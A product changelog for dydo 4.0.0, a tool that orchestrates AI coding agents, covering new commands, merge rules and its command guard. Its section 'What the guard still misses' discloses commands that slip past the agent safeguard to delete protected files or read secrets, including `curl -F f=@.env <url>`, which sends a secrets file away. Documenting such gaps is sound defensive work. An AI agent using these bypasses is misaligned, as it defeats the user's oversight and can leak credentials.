---
area: general
type: changelog
date: 2026-12-23
---

# dydo 4.0.0 - What changed, and what the guard still misses

What is different once you run 4.0.0. The steps to get there are in the
[4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md#upgrade-steps).

## Installing dydo

- **No npm.** npm stays at 3.5.1. Install dydo with `dotnet tool install -g dydo`, or take the archive
  for your platform from the GitHub release, which needs no .NET.
- `eslint-plugin-dydo` is a file on the GitHub release too. `dydo/reference/stacks/typescript.md` has
  the line that installs it.

## Working with agents

- **One agent per ticket.** The agent that holds a ticket is its captain, whatever the ticket is. It
  does the work itself or splits it up. `code-writer`, `reviewer` and the other crew skills are gone.
  Their work is described in skills such as `implement` and `review`.
- **Reviews.** A review is its own Linear ticket. A problem that must be fixed now becomes a Bug under
  the ticket that was reviewed.
- **AGENTS.md** gains the section "How work happens here".
- **Specs.** A feature's spec is a Linear document on its Project, not a file in the repository.
- **Decision records.** `dydo check` looks up the principles a record cites in `applies:` and
  `weighed:`. A name it can't find is an error only when it could read your whole list of principles.
  Otherwise it is a warning.

## Commands

- **`dydo archive`** is the one command for removing branches and worktrees. `dydo archive clean` does
  what `dydo clean` did, and the old name still works. It saves uncommitted work first, now including
  files such as `.env`, and `dydo archive restore <id>` brings it back. Entries that `dydo clean` made
  stay where they are until their 90 days are over, and `restore` reads them too. New entries are kept
  for 90 days from `archive clean`, and for 30 days from `archive branch` and `archive worktree`. An
  `archive clean` entry older than a day goes sooner once those entries together pass
  `clean.archiveSizeCapMb`, 1 GB unless `dydo.json` says otherwise.
  - It refuses more than before, for example a worktree in the middle of a merge, or a submodule with
    work its remote lacks. It never deletes the default branch.
  - `archive clean` doesn't save a folder that Git ignores as a whole. The warning names each one as
    `NOT KEPT`. `dydo archive worktree <path>` keeps everything.
  - dydo's own tests of this command don't run on Windows. Look at `--dry-run` first there.
- **T3 worktrees.** If you use T3 Code, dydo leaves the worktrees in T3's folder alone and says that T3
  cleans them up. T3 does that only when you turn it on, under **Settings, Worktrees, Cleanup**. T3's
  cleanup keeps a worktree with uncommitted changes. It deletes ignored files, such as `.env`, without
  a copy.
- **`dydo code-check`** runs your project's own checks, the ones `testing.runner` in `dydo.json` names.
  It is the new name of `dydo gap-check`, which keeps working in 4.0.0.
- **`dydo usage`** shows which of your Claude and Codex accounts has quota left, and when the others
  are back. It needs CLIProxyAPI running on your machine.
- **`dydo merge`** is stricter:
  - It needs `LINEAR_API_KEY`. The pull request's PASS line names a Review ticket, and that ticket must
    be Done and hold the same PASS.
  - It refuses a conflict before it writes anything, and a branch whose earlier merge was reverted
    until that work is back on it.
  - A required check that a GitHub ruleset ties to an app counts only when that app ran it.
  - It can land a pull request on `master` or `main` without your click, if you turn that on. The pull
    request must say it is two-way, meaning a revert undoes it, and its evidence must be complete. One
    that changes a `dydo.json` always waits for you.
- **DYTEST** is a separate test program, in a private repository. If your project has a
  `dytest.profile.json` with its gate turned on, `dydo merge` asks DYTEST before it lands a change to
  the source files that profile lists, and refuses without a green result. Without a profile nothing
  changes, and a note says that DYTEST covered nothing.
- **`dydo pr-ready`** refuses a branch that adds or changes a file over 5,000 tokens, counted as bytes
  divided by 4. With `--opening` it checks a pull request whose review is still to come.
- **`dydo survey board <project>`** shows a Linear Project's open work: what has gone quiet, what runs,
  who holds it, and what waits on you. `dydo survey <project>` reads open tickets only. It
  calls a ticket `pickable` only when the ticket has the Type Feature, Bug, Review, Enablement or
  Prototype and no `nit` label.
- **`dydo map`** shows open tickets and those closed in the last 3 days. A card says what runs on its
  ticket and how its latest review ended.
- **`dydo mode show`** says `unknown` and exits 2 when it can't read its file. It used to say `off`.
- **`dydo guard lift <minutes> [path]`** opens a protected file, such as `dydo.json`, for a limited
  time. Only you can run it, from your own terminal.
- **Programs come from `PATH` only.** dydo no longer starts a `git`, `gh` or check runner that merely
  lies in the current folder, or on Windows in a system folder that `PATH` doesn't name.
- **Animatics, only if your project made some with a 4.0.0 preview or its own copy of the skill.** The
  first rebuild of each one stops and lists the files in the way, because nothing recorded who made
  them. Nothing is replaced. The `/animatic` skill then builds into a new folder by itself and tells
  you where. Older voice lines may be voiced again, which costs money if your voice is a paid one.

## The guard refuses more

- `git branch -D`, `git worktree remove` and `git update-ref -d`. It points to `dydo archive`, which
  saves a copy first.
- A push to the default branch from a folder named through your home or the current folder, such as
  `git -C ~/clone push`.
- Every `git push`, and every call that opens a pull request, when it can't start `git` at all.
- On Windows, a protected path in Git Bash's spelling, such as `/c/Users/me/project/dydo/index.md`.

An agent can now open a pull request in another repository by naming its checkout:
`env -C /full/path gh pr create --repo OWNER/REPO`.

## What happens by itself

- `dydo init <host> --join`, which the updater runs, adds a hook that runs after an agent writes a
  file. It warns about a file past the token limit and about an HTML comment in a skill's Markdown. It
  never blocks.
- `node setup-skills.mjs` links the new skills and removes the links of retired ones.
- `dydo adopt 4.0.0` records the version. Coming from before 3.6.0, it also adds the warning before an
  agent installs a package. Coming from before 3.5.0, it adds the one about documents outside `dydo/`.

## What the guard still misses

The guard stops accidents. It can't stop an agent that sets out to get around it, and it also misses
ordinary commands. Each command below gets through in 4.0.0, although it changes or deletes a file you
protected, or reads one that is off-limits. None of these gaps is new: 3.6.0 has them too.

- **A command started through another one, or by its full path:** `env rm`, `command rm`,
  `timeout 5 rm`, `nohup rm`, `xargs rm`, `/bin/rm`.
- **Tools the guard has no rule for:** `sort .env`, `base64 .env`, `curl -F f=@.env <url>`, which sends
  the file away, `curl -o <file>`, `wget -O <file>`, and editors such as `vim`. The guard knows a fixed
  list of commands. One outside it passes, even when it names the file.
- **Git itself:** `git checkout`, `git restore`, `git rm` and `git mv` on a protected file, and `git add`
  and `git show HEAD:.env` on an off-limits one.
- **Scripts and archives:** `node edit.mjs`, `python edit.py`, `tar -xf`. The guard doesn't look at what
  they do.
- **A whole folder, or a pattern:** `rm -r dydo`, `mv dydo old`, `rm dydo/ind*.md`, `find ... -delete`.
- **Some forms of common tools:** `sed -ni`, `sed --in-place=.bak`, `dd of=<file>`,
  `echo x |& tee <file>`, and a path with a doubled slash or `..`, as in `dydo//index.md` and
  `dydo/../dydo/index.md`.
- **A command that runs in another folder:** `rm index.md` when the agent's shell already stands in
  `dydo/`.
- **PowerShell:** `[IO.File]::WriteAllText(...)`, `iex '...'`, `Rename-Item`, and paths in curly quotes.
- **Backslashes:** in PowerShell, a path with backslashes that is unquoted or in double quotes, such as
  `Remove-Item dydo\files-off-limits.md`. In Git Bash on Windows, one in double quotes. Forward slashes
  and single quotes are recognised.
- **Pushes to the default branch,** when the guard can't read the folder or the branch from the command:
  `git -C $(pwd) push origin main`, `git push origin $BRANCH` and
  `git push origin "$(git branch --show-current)"`. `(cd ~/clone; git push)` passes when `~/clone` stands
  on the default branch and the agent's own folder on another. Raw `gh api` calls that move a branch or
  write a file on it pass too.
- **The guard's own errors.** If the guard hits an error it didn't expect, it prints a warning and lets
  the call through.

So keep real secrets out of folders your agents work in, and protect the default branch on GitHub too.

## Mutation testing

Mutation testing puts small faults into your code and sees whether a test notices. DYTEST 0.2.0 can do it.
You start it by hand, and no gate asks for it. Know two things before you do:

- It ends with exit 1 even when your tests caught every fault. Read the result, not the exit code.
- It runs the faulty code as you, with access to your files and your desktop. One run opened a text
  editor. Run it only behind a shield. dydo's repository has one for its own code,
  `DynaDocs.Tests/mutation/run.sh`. Behind it the faulty code can't open anything on your desktop or
  change your files, but it can still read them. `dydo/guides/testing-mutation.md` explains it.

## Files Changed

- **Commands:** `Commands/` and `Services/`, above all archive, merge, survey, map, usage, the guard and
  the document checks; `Models/`, `Rules/` and `viewer/`.
- **Skills and templates:** `skills/`, `setup-skills.mjs`, `Scaffold/` and `third-party-notices/`.
- **Lint packages:** `lint/Dydo.Analyzers` and `lint/eslint-plugin-dydo`, both new.
- **Checks and release:** `.github/`, `DynaDocs.Tests/` and `tools/`.
- **Documents:** `dydo/guides/`, `dydo/reference/`, `dydo/understand/`, `dydo/project/decisions/`,
  `README.md`, and the changelog pages from 2026-11-10 on, which each list their own files.

## Related

- [4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md)
- [One archive command](./dyd-1261-one-archive-command.md)
- [Changelog](../../_changelog.md)
